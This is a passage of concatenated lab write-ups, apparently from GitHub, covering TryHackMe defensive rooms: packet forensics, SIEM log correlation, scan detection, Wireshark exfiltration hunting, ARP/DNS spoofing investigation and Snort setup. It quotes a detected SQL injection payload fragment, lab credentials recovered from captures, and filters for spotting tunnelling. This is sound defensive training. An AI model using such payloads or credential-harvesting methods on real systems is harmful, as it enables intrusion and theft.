![HTML Artifact Hex Decoding]<img width="675" height="582" alt="2 2" src="https://github.com/user-attachments/assets/71660b4b-b97d-4c3e-9ded-8ef166b18bb1" />

### Image Reconstruction
Inspected reassembled graphic artifacts under the Images tab, identifying tracking pixel `ads.bmp` retrieved over HTTP port 80.
![Image Reconstruction]<img width="822" height="618" alt="2 3" src="https://github.com/user-attachments/assets/11cdf350-a292-4064-8c4c-22e08892db2a" />

### Network Anomaly Identification
Checked the Anomalies tab for protocol errors and identified a TLS boundary mismatch error in frame 36255.
![Network Anomaly Identification]<img width="827" height="584" alt="2 4" src="https://github.com/user-attachments/assets/cb25f475-96f0-407c-a2a7-cf15c4614a78" />

### Email Message Extraction
Switched to the Messages tab to inspect extracted email communications, uncovering notification messages sent from Facebook.
![Email Message Extraction]<img width="823" height="580" alt="2 5" src="https://github.com/user-attachments/assets/3ecdb739-eeab-4ec9-a67c-1139ba4a35d1" />

### Email Content & Attachment Extraction
Opened an email sent by Branson Matheson to view message details regarding cloud host providers outside the US and inspect attached `.eml`/`.html` files.
![Email Content & Attachment Extraction]<img width="820" height="574" alt="2 6" src="https://github.com/user-attachments/assets/8c56fb3d-0975-49e4-9f7e-18fd7ad4ef6c" />

---

## Part 3: Deep Session Inspection & Data Harvesting

### Passive OS Fingerprinting
Examined host `131.151.37.122` to view passive OS fingerprinting results (p0f and Satori TCP), identifying the operating system as Windows NT 4.0 / Windows 98.
![Passive OS Fingerprinting]<img width="823" height="586" alt="3 1" src="https://github.com/user-attachments/assets/5c37c64c-c042-42e5-ab7d-9b348183a817" />

### TCP Session Tracking
Investigated active TCP session start timestamps and client port numbers for endpoint `131.151.32.91`.
![TCP Session Tracking]<img width="821" height="584" alt="3 2" src="https://github.com/user-attachments/assets/2529b3f7-9623-4649-878d-c2cc87a36a00" />

### IMAP Session Traffic Analysis
Expanded incoming connection details on `131.151.37.122` to analyze IMAP email traffic operating on TCP port 143.
![IMAP Session Traffic Analysis]<img width="821" height="583" alt="3 3" src="https://github.com/user-attachments/assets/d0bb7311-3fb3-48ef-8aee-033cc6147ba7" />

### TCP Sequence Number Inspection
Switched to the Frames tab view to inspect Frame 9 headers and extract the TCP Sequence Number (`2AD77400`).
![TCP Sequence Number Inspection]<img width="823" height="577" alt="3 4" src="https://github.com/user-attachments/assets/576778e8-279e-495d-a95b-e8cd91a87f6f" />

### Parameter Filtering
Filtered parameters by `Content-Type` to review IMAP FETCH response frames and associated payload MIME types.
![Parameter Filtering]<img width="822" height="583" alt="3 5" src="https://github.com/user-attachments/assets/f71bfbcd-6eff-4889-baa9-0f5abbc00d00" />

### USB Driver Artifact Search
Filtered reconstructed files using keyword `usb` to locate and extract ASIX USB 2.0 Ethernet adapter driver document `ed-usb2.0_ax88772.htm`.
![USB Driver Artifact Search]<img width="821" height="578" alt="3 6" src="https://github.com/user-attachments/assets/5607ca9b-d299-410f-9161-e23e5b069b43" />

### Lumia Graphic Asset Extraction
Filtered files using keyword `lumia` to isolate image file `MMD_Lumia535_Sin.jpg` extracted from Akamai CDN servers.
![Lumia Graphic Asset Extraction]<img width="820" height="587" alt="3 7" src="https://github.com/user-attachments/assets/6573850c-8e56-41dc-ac06-9c16f923bd10" />

### Keyword File Search
Searched reconstructed files with keyword `fish` to locate image files downloaded over TCP port 80 from host `50.22.95.9`.
![Keyword File Search]<img width="823" height="584" alt="3 8" src="https://github.com/user-attachments/assets/307a7f80-68df-4f59-873d-2d04ef4fcd4f" />

### Cleartext POP3 Password Extraction
Reviewed captured credentials under the Credentials tab to extract plaintext POP3 login details for `homer.pwned.se@gmx.com` (Password: `spring2015`).
![Cleartext POP3 Password Extraction]<img width="821" height="584" alt="3 9" src="https://github.com/user-attachments/assets/d63c201d-9ace-4fc8-ac5e-5c2b562e158b" />

### DNS Resolution Lookup
Filtered DNS queries for frame keyword `62001` to trace resolution requests for mail server host `pop.gmx.com`.
![DNS Resolution Lookup]<img width="820" height="582" alt="3 10" src="https://github.com/user-attachments/assets/1ac902e6-f73e-4e54-9a74-15c43a754fab" />

---

## Part 4: Completion Verification

### Room Completion Badge
Final challenge completion screenshot demonstrating successful extraction of all forensic flags and room completion.
![Room Completion Badge]<img width="1365" height="645" alt="4" src="https://github.com/user-attachments/assets/a9fede7d-8dc4-4830-beb4-1e48e4b0b3a6" />




# 🛡️ Perimeter Log Analysis & Threat Detection Walkthrough

## 📌 Project Overview
This repository contains a comprehensive SIEM and log analysis investigation covering perimeter defense systems including **Firewalls, Web Application Firewalls (WAF), VPN Authentication servers, and Intrusion Detection Systems (IDS)**. By correlating multi-source log telemetry, this walkthrough traces an adversary from initial reconnaissance and brute-force attempts to successful internal compromise, C2 beaconing, and data exfiltration.

### 🛠️ Tools & Telemetry Analyzed
* **Log Sources:** `firewall.log`, `waf_logs.txt`, `vpn_auth.log`, `ids_alerts.log`
* **Analysis Tools:** Linux CLI utilities (`grep`, `cut`, `sort`, `uniq`, `cat`, `Pluma Text Editor`)
* **Threat Vectors Identified:** Sequential Port Scanning, SQL Injection (SQLi), VPN Password Spraying, Account Takeover, C2 Channel Establishment, and Data Exfiltration

---

## Part 1: Initial Perimeter Log Inspection

### Firewall Port Scan Detection
Inspected `firewall_logs.txt` in Pluma text editor to identify sequential TCP connection attempts from external IP `203.0.113.10` targeting various ports on `10.0.0.20`, confirming active port scanning.
![Firewall Port Scan Detection]<img width="818" height="577" alt="1 1" src="https://github.com/user-attachments/assets/7b9b341a-e45e-4b78-97fc-ab0a7355cb9d" />

### WAF SQL Injection Alert
Analyzed `waf_logs.txt` to uncover web attack payloads, identifying a blocked SQL Injection attempt from IP `198.51.100.12` executing a `UNION SELECT user,pass FROM users` payload (Rule ID: 942100).
![WAF SQL Injection Alert]<img width="819" height="576" alt="1 2" src="https://github.com/user-attachments/assets/c082b732-803c-4c30-9c26-209edfa9d441" />

### VPN Brute Force Identification
Reviewed initial entries in `vpn_logs.txt` to detect automated password spraying/brute force attempts targeting privileged accounts (`admin`, `administrator`, `root`) originating from `45.137.22.13`.
![VPN Brute Force Identification]<img width="823" height="558" alt="1 3" src="https://github.com/user-attachments/assets/a6f8836a-f0d3-4896-a301-e881f36afa78" />

### Persistent VPN Failure Tracking
Continued tracking `45.137.22.13` within `vpn_logs.txt` to measure the scale of authentication attempts against common user accounts like `guest`, `user`, and `anonymous`.
![Persistent VPN Failure Tracking]<img width="819" height="585" alt="1 4" src="https://github.com/user-attachments/assets/cab84830-3f4c-47fb-adf6-fd62753a6783" />

---

## Part 2: Terminal-Based Log Correlation & Intrusion Analysis

### Firewall Blocked Rule Filtering
Utilized terminal commands (`grep -i "block" firewall.log`) to isolate denied connections, revealing targeted port probes from `203.0.113.45` against high-value internal endpoints.
![Firewall Blocked Rule Filtering]<img width="843" height="574" alt="2 1" src="https://github.com/user-attachments/assets/9a1f0a04-4c57-4a0b-9434-c75c1b624aff" />

### Perimeter Scan Profiling
Analyzed firewall blocked records to map recurring port scan patterns targeting SSH (22), SMB (445), and RDP (3389) ports across internal subnets (`10.0.0.20`, `10.0.0.51`, `10.0.0.60`).
![Perimeter Scan Profiling]<img width="831" height="568" alt="2 2" src="https://github.com/user-attachments/assets/13300c28-8f6f-4e5a-ba0e-3ecf76b74f0f" />

### VPN Failed Auth Aggregation
Executed pipeline `cat vpn_auth.log | grep FAIL | cut -d' ' -f3 | sort -nr | uniq -c` to frequency-count failed logins, isolating `203.0.113.45` with 118 failed attempts targeting account `svc_backup`.
![VPN Failed Auth Aggregation]<img width="823" height="566" alt="2 3" src="https://github.com/user-attachments/assets/227875d7-250b-4d70-be5e-1314db1e5e4d" />

### Account Compromise Verification
Filtered `vpn_auth.log` for `203.0.113.45` to identify the exact timestamp (`2025-09-03 02:19:40`) where brute-force succeeded, resulting in account takeover for `svc_backup` and internal IP assignment `10.0.0.23`.
![Account Compromise Verification]<img width="812" height="558" alt="2 4" src="https://github.com/user-attachments/assets/26149480-04a0-447e-95d9-7f04e51b5a69" />

### Firewall Whitelist Verification
Analyzed baseline network activity using `grep "ALLOW"` on `firewall.log` to establish legitimate connection patterns across internal services.
![Firewall Whitelist Verification]<img width="815" height="561" alt="2 5" src="https://github.com/user-attachments/assets/e5bd33a0-f632-4b1d-81f7-15bb59926c04" />

### Target Host Activity Tracing
Traced network traffic against host `10.0.0.60` (`cat firewall.log | grep 10.0.0.60`), identifying allowed external connections originating from external threat actor IP `198.51.100.77`.
![Target Host Activity Tracing]<img width="820" height="558" alt="2 6" src="https://github.com/user-attachments/assets/bbd27745-a1fd-4605-80ec-3d2414e95270" />

### IDS Alert Querying
Queried Intrusion Detection System logs (`cat ids_alerts.log | grep 198.51.100.77`) to verify whether traffic associated with external IP `198.51.100.77` triggered security signatures.
![IDS Alert Querying]<img width="830" height="591" alt="2 7" src="https://github.com/user-attachments/assets/673376f7-d865-4fbc-92ba-2c01b0903ed3" />

### C2 Beaconing & Data Exfiltration Detection
Analyzed IDS alerts to confirm active compromise: detected `ET TROJAN Possible C2 Beaconing` outbound from `10.0.0.60:30071` to `198.51.100.77:4444` and `ET INFO Possible HTTP POST Large Upload` exfiltration alerts from `10.0.0.51` to `198.51.100.77:8080`.
![C2 Beaconing & Data Exfiltration Detection]<img width="822" height="589" alt="2 8" src="https://github.com/user-attachments/assets/3cfcdf34-1b05-4af9-8032-ee4b13b1bea5" />

---

## Part 3: Challenge Completion

### TryHackMe Room Completion
Successfully identified all malicious IPs, attack vectors, compromised accounts, and C2 exfiltration channels, completing all challenge objectives.
![TryHackMe Room Completion]<img width="1365" height="645" alt="3" src="https://github.com/user-attachments/assets/f7f60719-083a-4084-a524-c1da657b5467" />




# 🛡️ Network Discovery Detection Walkthrough

## 📌 Project Overview
This repository details a security analysis walk-through focused on detecting network discovery activity—including ICMP ping sweeps and stealthy TCP port scans—using both Linux Command Line Interface (CLI) log parsing tools and the Elastic Stack (Kibana Discover).

### 🛠️ Tools & Technologies Used
* **Log Analysis Utilities:** `cut`, `uniq`, `head`, `cat`
* **SIEM / Visualization:** Elastic Stack / Kibana Discover
* **Telemetry Data:** Zeek Connection Logs (`zeek.conn`) formatted in CSV & JSON
* **Detection Objectives:** Uncovering internal ICMP sweeps, external TCP SYN scans, and connection state anomalies (`S0`)

---

## Part 1: CLI Log Inspection & Traffic Parsing

### CSV Log Directory & Structure Verification
Navigated to `/Downloads/logs` and verified header fields across session CSV files (`log-session-0.csv`, `log-session-1.csv`, `log-session-2.csv`) using `head -n2` to examine Zeek connection fields (`id.orig_h`, `id.resp_h`, `conn_state`).
![CSV Log Directory & Structure Verification]<img width="678" height="555" alt="1 1" src="https://github.com/user-attachments/assets/227960e1-6570-4ea1-9534-66b208b027a9" />

### Internal Host Connection Volume Analysis
Executed `cat log-session-2.csv | cut -d',' -f3 | uniq -c` to aggregate log entries, isolating host `192.168.230.127` responsible for 2,276 log events.
![Internal Host Connection Volume Analysis]<img width="677" height="572" alt="1 2" src="https://github.com/user-attachments/assets/103a58d6-2d95-4aa6-b5a7-41606e22f23c" />

### External Port Scan Trace
Parsed `log-session-1.csv` using `cut -d',' -f3,4,5,6` to inspect source and destination pairings, revealing an external TCP port scan originating from `203.0.113.25:39120` against target `192.168.230.145` across multiple destination ports (`5922`, `5850`, `9500`, `57797`).
![External Port Scan Trace]<img width="672" height="581" alt="1 3" src="https://github.com/user-attachments/assets/01e4e17f-bade-4629-8528-ad91571aa2e5" />

---

## Part 2: Elastic / Kibana SIEM Analysis

### ICMP Host Discovery Ping Sweep
Filtered events in Elastic Discover to trace internal host discovery, identifying an ICMP ping sweep initiated by `192.168.230.127` across sequential subnet IPs (`203.0.113.167` through `203.0.113.171`).
![ICMP Host Discovery Ping Sweep]<img width="976" height="610" alt="2 1" src="https://github.com/user-attachments/assets/0640eb7a-529a-4445-9a77-93196d7d09ef" />

### SYN Scan & Connection State Visualization
Filtered 2,005 logs in Elastic Discover to analyze external port scanning from `203.0.113.25`. Noted the `zeek.conn.conn_state` tagged as `S0` (SYN sent, no response returned), confirming non-established scan probes.
![SYN Scan & Connection State Visualization]<img width="977" height="589" alt="2 2" src="https://github.com/user-attachments/assets/f8549ea9-262a-4530-8eb7-fe2a944d4b6a" />

### Network Protocol Distribution Analysis
Inspected `network.protocol` field statistics in Elastic Discover across 4,279 dataset records to calculate overall traffic breakdown (94.0% TCP, 6.0% ICMP).
![Network Protocol Distribution Analysis]<img width="973" height="587" alt="2 3" src="https://github.com/user-attachments/assets/de5f2b1a-82a8-4fcf-883e-edce8ac8346a" />

---

## Part 3: Verification & Summary

### Module Completion
Completed the TryHackMe **Network Discovery Detection** room after successfully identifying all network scanning vectors and telemetry signatures.
![Module Completion]<img width="511" height="277" alt="3" src="https://github.com/user-attachments/assets/1c2888a2-0da0-487e-8cbe-ea05c850eab2" />




# Network Traffic Analysis & Data Exfiltration Investigation

## Executive Summary
This repository contains a comprehensive SOC analysis investigation focusing on identifying, analyzing, and documenting covert data exfiltration techniques across common network protocols (**DNS**, **FTP**, **HTTP**, and **ICMP**). Using **Wireshark**, raw packet captures (`.pcap`) were analyzed to isolate malicious anomalies, reconstruct TCP/UDP streams, recover stolen credentials, and extract exfiltrated data flags.

---

## 🛠️ Tools & Technologies
* **Analysis Tool:** Wireshark
* **Protocols Investigated:** DNS, FTP, HTTP, ICMP
* **Platform:** TryHackMe (Network Forensics & Threat Hunting Lab)

---

## 🔍 Investigation Breakdown

### 1. DNS Exfiltration Analysis (`dns_exfil.pcap`)
* **Objective:** Identify unauthorized DNS tunneling and data exfiltration concealed within standard DNS queries.
* **Filter Sequence & Steps:**
  * Applied `dns` filter to examine outbound query volume and target resolvers.
  * Filtered non-responsive queries via `dns.flags.response == 0` to isolate client-initiated requests.
  * Isolated anomalous, high-entropy subdomain requests using `dns && frame.len > 70`.
* **Findings:** Outbound DNS queries sent to public DNS (`8.8.8.8`) contained base-encoded payload strings prepended to `tunnelcorp.net` (e.g., `7qq6jqz7qj0jdp67lesa.tunnelcorp.net`, `m402zsui31iq5he05s9i.tunnelcorp.net`).

![DNS Traffic Initial Filter]<img width="891" height="613" alt="1 1" src="https://github.com/user-attachments/assets/b15e9e91-8458-40a3-81cf-9f729482dbfa" />
![DNS Query Inspection]<img width="887" height="602" alt="1 2" src="https://github.com/user-attachments/assets/f89087f7-5e62-4cda-abe2-4df0d44960f2" />
![DNS Packet Details]<img width="888" height="614" alt="1 3" src="https://github.com/user-attachments/assets/6f977437-0bd4-490c-8a1d-cbbcb08db44b" />
![DNS Response Flags Filter]<img width="891" height="631" alt="1 4" src="https://github.com/user-attachments/assets/8b0a037a-8553-4cb8-b5f2-3f141f9ca622" />
![DNS Length Filter]<img width="887" height="619" alt="1 5" src="https://github.com/user-attachments/assets/42f2dd40-d61a-4618-801f-c936ecee51f9" />
![DNS Payload Query Analysis]<img width="888" height="585" alt="1 6" src="https://github.com/user-attachments/assets/bcf9760b-713a-425b-b90a-fe43d859a300" />

---

### 2. FTP Plaintext & Exfiltration Investigation (`ftp_lab.pcap`)
* **Objective:** Detect unencrypted FTP authentication sessions and file transfer commands used for data exfiltration.
* **Filter Sequence & Steps:**
  * Filtered control and data channels using `ftp || ftp-data`.
  * Isolated authentication commands with `ftp.request.command == "USER" || ftp.request.command == "PASS"`.
  * Tracked uploaded files via `ftp contains "STOR"` and searched specific data streams (`ftp contains "csv"`, `ftp contains "guest"`).
  * Analyzed anomalous packet lengths using `ftp && frame.len > 90`.
* **Findings:** Captured cleartext credentials (`user:user123` and `guest:guest`). Reconstructed file uploads for `report_454.txt`, `customer_data.xlsx`, and `internal_passwords.csv`. Recovered an embedded flag inside Frame 2853.
* **Captured Flag:** `THM{ftp_exfil_hidden_flag}`

![FTP Traffic Filter]<img width="889" height="585" alt="2 1" src="https://github.com/user-attachments/assets/94ae4530-8cf4-40e6-b1be-7911c661ab38" />
![FTP Credentials Filter]<img width="888" height="591" alt="2 2" src="https://github.com/user-attachments/assets/b3d2937e-be91-405c-8fdc-92097e1214f1" />
![FTP STOR Command Filter]<img width="888" height="585" alt="2 3" src="https://github.com/user-attachments/assets/0e8cfadd-1b0e-49db-9736-18f319f1f536" />
![Follow TCP Stream 0]<img width="887" height="582" alt="2 4" src="https://github.com/user-attachments/assets/b82c7549-57ea-493e-84ed-08d2150d7a79" />
![FTP CSV Filter]<img width="889" height="583" alt="2 5" src="https://github.com/user-attachments/assets/752df174-55a9-4886-86bd-fd6aad277094" />
![FTP Guest User Filter]<img width="888" height="586" alt="2 6" src="https://github.com/user-attachments/assets/649a5bd7-27d1-4808-9df8-d220d728735e" />
![Follow TCP Stream 2809]<img width="887" height="599" alt="2 7" src="https://github.com/user-attachments/assets/7104fa3b-8ed4-40db-b064-2ee172696da6" />
![FTP Frame Length Filter]<img width="889" height="590" alt="2 8" src="https://github.com/user-attachments/assets/41a5199f-0c18-4f7b-a5e0-362034d53983" />
![FTP Hidden Flag Frame 2853]<img width="888" height="586" alt="2 9" src="https://github.com/user-attachments/assets/3d8968bb-2849-4b00-af4e-dacdcab4345f" />

---

### 3. HTTP POST Payload Exfiltration (`http_lab.pcap`)
* **Objective:** Analyze HTTP POST traffic targeting external cloud sync services.
* **Filter Sequence & Steps:**
  * Filtered large outbound POST payloads using `http.request.method == "POST" and frame.len > 750`.
  * Reconstructed the TCP stream (`tcp.stream eq 3586`) to inspect the body of the HTTP request.
* **Findings:** An outbound POST request to `api.cloudsync-services.com/v1/sync/upload` exfiltrated plain-text corporate secrets, including Finance Department credentials (`finance_admin`), database connection strings (`db01.internal.corp:5432`), SSH key fingerprints, and IR incident notes.
* **Captured Flag:** `THM{http_raw_3xf1ltr4t10n_succ3ss}`

![HTTP POST Length Filter]<img width="888" height="588" alt="3 1" src="https://github.com/user-attachments/assets/adeaeb11-f7df-4047-82fb-794f7e1ae63b" />
![HTTP TCP Stream Reconstuction]<img width="889" height="588" alt="3 2" src="https://github.com/user-attachments/assets/a57bea67-4e56-4006-ab5d-dbd50fa02c8b" />

---

### 4. ICMP Payload Tunneling (`icmp_lab.pcap`)
* **Objective:** Detect covert data transfer hidden within ICMP Echo Request payloads.
* **Filter Sequence & Steps:**
  * Filtered general ICMP traffic using `icmp`.
  * Isolated outbound echo requests using `icmp.type == 8`.
  * Identified oversized ping packets using `icmp.type == 8 and frame.len > 100`.
  * Inspected packet bytes on Frame 8392 to extract payload content.
* **Findings:** ICMP Echo Requests directed to `10.0.0.254` carried non-standard data bytes containing sensitive internal server notes, file hashes (`secret.txt`, `backup.tar.gz`), and secret flags.
* **Captured Flag:** `THM{1cmp_3ch0_3xf1ltr4t10n_succ3ss}`

![ICMP General Filter]<img width="893" height="587" alt="4 1" src="https://github.com/user-attachments/assets/66ae9eec-7f13-4194-81c4-a16ba2f29d8a" />
![ICMP Echo Requests Filter]<img width="890" height="583" alt="4 2" src="https://github.com/user-attachments/assets/530341d5-8528-4ba8-8e0d-f2c627065c59" />
![ICMP Length Filter]<img width="891" height="594" alt="4 3" src="https://github.com/user-attachments/assets/ca42b71e-bdf4-4109-b8c8-d620f9ebadb5" />
![ICMP Packet Bytes Inspection]<img width="884" height="591" alt="4 4" src="https://github.com/user-attachments/assets/425fa58c-5f4f-4544-b1a9-81313cb1bc42" />

---

## 🚩 Extracted Artifacts & Flags Summary

| Protocol | Exfiltrated Data / Credentials | Target / Endpoint | Recovered Flag |
| :--- | :--- | :--- | :--- |
| **DNS** | Base-encoded subdomain queries | `tunnelcorp.net` | N/A |
| **FTP** | `user:user123`, `guest:guest`, `internal_passwords.csv` | `185.203.119.12` | `THM{ftp_exfil_hidden_flag}` |
| **HTTP** | Finance Admin creds, DB passwords, SSH Fingerprints | `api.cloudsync-services.com` | `THM{http_raw_3xf1ltr4t10n_succ3ss}` |
| **ICMP** | File hashes, system notes embedded in Echo Requests | `10.0.0.254` | `THM{1cmp_3ch0_3xf1ltr4t10n_succ3ss}` |

---

## 🛡️ Recommended SOC Mitigations
1. **DNS Monitoring:** Deploy DNS Sinkholing and inspect query entropy/length to detect DNS tunneling tools.
2. **Protocol Enforcement:** Enforce SFTP/FTPS over legacy plain-text FTP and restrict direct outbound FTP access.
3. **DLP & HTTP Inspection:** Implement outbound Data Loss Prevention (DLP) solution to inspect HTTP POST request bodies for plain-text secrets and internal API paths.
4. **ICMP Rate Limiting & Inspection:** Block or inspect ICMP Echo Requests containing payload sizes greater than standard echo headers.

---

## 🎉 Room Completion
![TryHackMe Room Completed]<img width="1365" height="643" alt="5" src="https://github.com/user-attachments/assets/d5aeef89-1973-4e8d-801f-c8c6e7213eb2" />




# Man-in-the-Middle (MitM) & Credential Harvesting Investigation

## Executive Summary
This repository documents a SOC analyst investigation of a Man-in-the-Middle (MitM) attack captured in `network_traffic.pcap`. Using **Wireshark**, the analysis traces the attacker's path from **ARP Cache Poisoning** to **DNS Spoofing**, culminating in the successful interception of cleartext corporate credentials submitted to a fake login portal (`corp-login.acme-corp.local`).

---

## 🛠️ Tools & Protocols Analyzed
* **Analysis Tool:** Wireshark
* **Protocols Investigated:** ARP, DNS, HTTP
* **Network Infrastructure:**
  * **Legitimate Gateway:** `192.168.10.1` (`02:aa:bb:cc:00:01`)
  * **Attacker System:** `192.168.10.55` (`02:fe:fe:fe:55:55`)
  * **Victim System:** `192.168.10.10` (`02:aa:bb:14:b6:8b`)

---

## 🔍 Investigation Breakdown

### 1. ARP Spoofing & Cache Poisoning (`network_traffic.pcap`)
* **Objective:** Identify unauthorized address resolution responses attempting to hijack local subnet traffic.
* **Filter Sequence & Steps:**
  * Analyzed general ARP traffic using `arp`.
  * Filtered frame sources using `arp.src.hw_mac == 02:aa:bb:cc:00:01` to inspect legitimate gateway announcements.
  * Filtered Gratuitous ARP messages using `(arp.isgratuitous == True) && (arp.src.hw_mac == 02:aa:bb:cc:00:01)`.
  * Isolated conflicting claims to the gateway IP using `(arp.src.proto_ipv4 == 192.168.10.1)`.
  * Pinpointed rogue ARP replies with `(arp.src.proto_ipv4 == 192.168.10.1) && (arp.src.hw_mac == 02:fe:fe:fe:55:55)`.
* **Findings:** 
  * MAC address `02:fe:fe:fe:55:55` (`192.168.10.55`) continuously transmitted spoofed ARP replies claiming ownership of gateway IP `192.168.10.1`.
  * Wireshark flagged duplicate IP address detection for `192.168.10.1`, confirming active ARP poisoning against victim `192.168.10.10`.

![ARP Protocol Capture]<img width="892" height="588" alt="1 1" src="https://github.com/user-attachments/assets/3a4a9076-37ea-4cfa-9b5c-33be02003946" />
![ARP Source Filter Overview]<img width="887" height="583" alt="1 2" src="https://github.com/user-attachments/assets/934ef51f-7169-424d-8a3f-315462f4aa80" />
![ARP Target Address Mapping]<img width="891" height="582" alt="1 3" src="https://github.com/user-attachments/assets/1e9e0e87-c90e-4d29-9051-ca68088951be" />
![Gratuitous ARP Filter Analysis]<img width="890" height="588" alt="1 4" src="https://github.com/user-attachments/assets/3f1f923a-b82e-46f3-b1fc-a5e8b9cfcfec" />
![Gateway IP Conflict Filter]<img width="891" height="591" alt="1 5" src="https://github.com/user-attachments/assets/ed17c327-c167-44f7-849c-c21776c1bafe" />
![Rogue ARP Spoofing Confirmation]<img width="886" height="585" alt="1 6" src="https://github.com/user-attachments/assets/f50f8df5-ba8d-4f3a-a1c7-64209677d220" />

---

### 2. Rogue DNS Server & DNS Poisoning
* **Objective:** Verify if intercepted DNS traffic was forged to redirect users to a malicious endpoint.
* **Filter Sequence & Steps:**
  * Filtered legitimate DNS resolutions for the internal domain using `dns.flags.response == 1 && dns.qry.name == "corp-login.acme-corp.local"`.
  * Excluded responses from legitimate DNS server `8.8.8.8` using `dns.flags.response == 1 && ip.src != 8.8.8.8 && dns.qry.name == "corp-login.acme-corp.local"`.
* **Findings:** 
  * Attacker node `192.168.10.55` spoofed DNS responses for target query `corp-login.acme-corp.local`, redirecting client requests to the rogue IP address instead of upstream DNS resolvers.

![Legitimate DNS Response Filter]<img width="908" height="584" alt="2 1" src="https://github.com/user-attachments/assets/73cb15c5-f1b8-415c-ac9d-34eb76dfe29a" />
![Spoofed DNS Response Filter]<img width="905" height="583" alt="2 2" src="https://github.com/user-attachments/assets/993d74b8-3f1d-4686-b56a-786f6c2bc81c" />

---

### 3. HTTP Interception & Credential Harvesting
* **Objective:** Extract data submitted over the compromised HTTP session.
* **Filter Sequence & Steps:**
  * Filtered HTTP traffic between victim and attacker with `http && ip.src == 192.168.10.10 && ip.dst == 192.168.10.55`.
  * Reconstructed the TCP payload stream using `tcp.stream eq 94`.
* **Findings:** 
  * Victim `192.168.10.10` issued `GET /login` followed by a `POST /login` request to `corp-login.acme-corp.local`.
  * Plaintext user credentials were captured in the POST body payload.
* **Captured Credentials:** `username=alice` | `password=Secret123!`

![HTTP Host Interception Filter]<img width="905" height="577" alt="3 1" src="https://github.com/user-attachments/assets/d2a5f390-ae98-48d1-86db-7f576a775686" />
![HTTP Stream Credential Harvesting]<img width="905" height="591" alt="3 2" src="https://github.com/user-attachments/assets/f91b4220-4923-4994-ae75-e7148a7ce87c" />

---

## 📊 Key Threat Indicators (IoCs)

| Category | Indicator Value | Role / Description |
| :--- | :--- | :--- |
| **Attacker MAC** | `02:fe:fe:fe:55:55` | Source of ARP & DNS spoofing responses |
| **Attacker IP** | `192.168.10.55` | Host running rogue DNS & web harvesting server |
| **Victim IP** | `192.168.10.10` | Targeted client machine |
| **Gateway IP / MAC** | `192.168.10.1` / `02:aa:bb:cc:00:01` | Legitimate local network gateway |
| **Target Hostname** | `corp-login.acme-corp.local` | Spoofed internal authentication service |
| **Exfiltrated Account** | `alice` : `Secret123!` | Intercepted login credentials |

---

## 🛡️ Recommended Mitigations
1. **Dynamic ARP Inspection (DAI):** Implement DAI on switch ports to correlate ARP requests/responses against binding databases and prevent ARP poisoning.
2. **DNSSEC & Authorized DNS:** Enforce DNSSEC and configure firewall rules to block unauthorized LAN hosts from responding on UDP port 53.
3. **Strict HTTPS Enforce (HSTS):** Enforce HTTPS across all corporate portals to ensure transport layer encryption prevents plaintext credential harvesting even during MitM scenarios.

---

##  Room Completion
![TryHackMe Room Completed]<img width="1365" height="645" alt="4" src="https://github.com/user-attachments/assets/0bac0684-e79e-4580-8aed-c2805c998b22" />



# TryHackMe — Snort (IDS/IPS) Complete Walkthrough

## Overview
This repository documents my hands-on walkthrough of the **TryHackMe Snort** room (`https://tryhackme.com/room/snort`). Snort is an open-source, rule-based Network Intrusion Detection and Prevention System (NIDS/NIPS) capable of live packet sniffing, packet logging, protocol analysis, PCAP investigation, and real-time alerting.

* **Snort Version:** `2.9.7.0 GRE (Build 149)`
* **Lab Environment:** Ubuntu VM (`~/Desktop/Task-Exercises`)
* **Tools Used:** `snort`, `traffic-generator.sh`, `nano`, `gedit`, `ps`, `cat`, `chown`

---

## Task 2: Interactive Material & VM Setup
* Launched the lab environment and verified the exercise folder at `~/Desktop/Task-Exercises`.
* Ran `sudo ./traffic-generator.sh` to preview the traffic menu used throughout the lab (ICMP, HTTP, TASK-6, TASK-7, and TASK-10 IPS exercises).
* Executed `sudo ./.easy.sh`, returning `Too Easy!`.

![Traffic Generator Menu]
<img width="794" height="613" alt="1 1" src="https://github.com/user-attachments/assets/9094700b-4ecf-4a1f-8a08-dd64b58944bd" />

![Easy Script Output]
<img width="790" height="607" alt="1 2" src="https://github.com/user-attachments/assets/e37cf608-cad1-4c2a-8891-3e3d73b1347c" />

---

## Task 4: First Interaction with Snort
* Verified the installed Snort version and build number:
  ```bash
  snort -V
  ```
  * **Output:** Snort `2.9.7.0 GRE (Build 149)` with `libpcap 1.9.1`, `PCRE 8.39`, and `ZLIB 1.2.11`.
* Validated the default Snort configuration file in **Test Mode (`-T`)**:
  ```bash
  sudo snort -c /etc/snort/snort.conf -T
  ```
  * `-c` specifies the configuration file path.
  * `-T` tests configuration syntax and preprocessors without starting live capture.
  * **Result:** `Snort successfully validated the configuration!`

![Snort Version]
<img width="790" height="612" alt="2 1" src="https://github.com/user-attachments/assets/51cb8ff1-ccf5-4fe5-8e05-b57dbaeb43af" />

![Snort Config Test Start]
<img width="791" height="612" alt="2 2" src="https://github.com/user-attachments/assets/3bb68d29-2310-4893-84ff-ac700f39cf05" />

![Snort Config Test Success]
<img width="790" height="612" alt="2 3" src="https://github.com/user-attachments/assets/fd39e926-1d61-41a9-89a5-2d9d9f95cdbf" />

---

## Task 5: Operation Mode 1 — Sniffer Mode
Used Snort as a real-time packet sniffer while generating live traffic with `sudo ./traffic-generator.sh`.

| Flag | Purpose |
| :--- | :--- |
| `-v` | Verbose mode — prints TCP/IP packet headers to the console |
| `-d` | Dump mode — displays application-layer payload data |
| `-e` | Link-layer mode — displays Ethernet/data-link headers |
| `-X` | Full packet dump — displays raw hex and ASCII payload bytes |

* Ran `sudo snort -v` and captured live **ICMP Echo Request/Reply** traffic (`192.168.175.129` ↔ `142.250.187.110` and `172.67.27.10`).
* Reviewed protocol breakdown statistics after stopping Snort (`Ctrl+C`), including total packets processed, IPv4 discards, and bad checksum counts (`16896`, `5786`, `6502` at `151 pkts/sec`, `7461`, and `4419` across test runs).
* Used `sudo snort -X` to inspect full hex and ASCII payloads of TCP port 80 traffic (`10.48.179.187:80 -> 10.48.118.230:53134`).

![Traffic Generator Terminal]
<img width="997" height="611" alt="3 1" src="https://github.com/user-attachments/assets/01b1cb10-fb3a-49d7-8291-994e6b8ae56e" />

![Traffic Generator Menu]
<img width="993" height="610" alt="3 2" src="https://github.com/user-attachments/assets/c9489945-75ec-4936-b1e6-7fd7bb6c45d8" />

![Snort Verbose Start]
<img width="995" height="609" alt="3 3" src="https://github.com/user-attachments/assets/e6e5ae8c-95e4-4772-9935-62bfe7c13048" />

![ICMP Traffic Capture]
<img width="997" height="602" alt="3 4" src="https://github.com/user-attachments/assets/339833b2-b488-420c-a589-4e4879ddc6b4" />

